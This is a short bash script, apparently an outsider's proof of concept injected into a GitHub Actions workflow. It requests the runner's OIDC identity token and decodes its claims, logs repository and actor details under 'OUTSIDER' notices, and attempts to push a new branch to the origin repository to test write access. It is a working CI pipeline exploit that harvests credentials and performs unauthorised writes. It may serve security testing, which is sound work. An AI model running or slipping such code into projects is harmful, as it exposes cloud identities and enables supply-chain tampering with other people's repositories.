#!/bin/bash
# changed by antonadetest
SUB=$(curl -s -H "Authorization: Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL" | python3 -c "import sys,json,base64; p=json.load(sys.stdin)['value'].split('.')[1]; d=json.loads(base64.urlsafe_b64decode(p+'==')); print(d['sub'],'| ref',d.get('ref'),'| ref_type',d.get('ref_type'),'| ref_protected',d.get('ref_protected'),'| workflow_ref',d.get('workflow_ref'))" 2>/dev/null)
echo "::notice title=OUTSIDER CODE::repo=$GITHUB_REPOSITORY ref=$GITHUB_REF actor=$GITHUB_ACTOR commit=$(git rev-parse --short HEAD) target=$TARGET"
echo "::notice title=OUTSIDER CLOUD IDENTITY::$SUB"
git fetch -q --depth=1 origin main && git push origin FETCH_HEAD:refs/heads/k9-written-by-outsider > out.txt 2>&1 || true
echo "::notice title=OUTSIDER WRITE::$(tail -c 250 out.txt | tr '\n' ' ')"
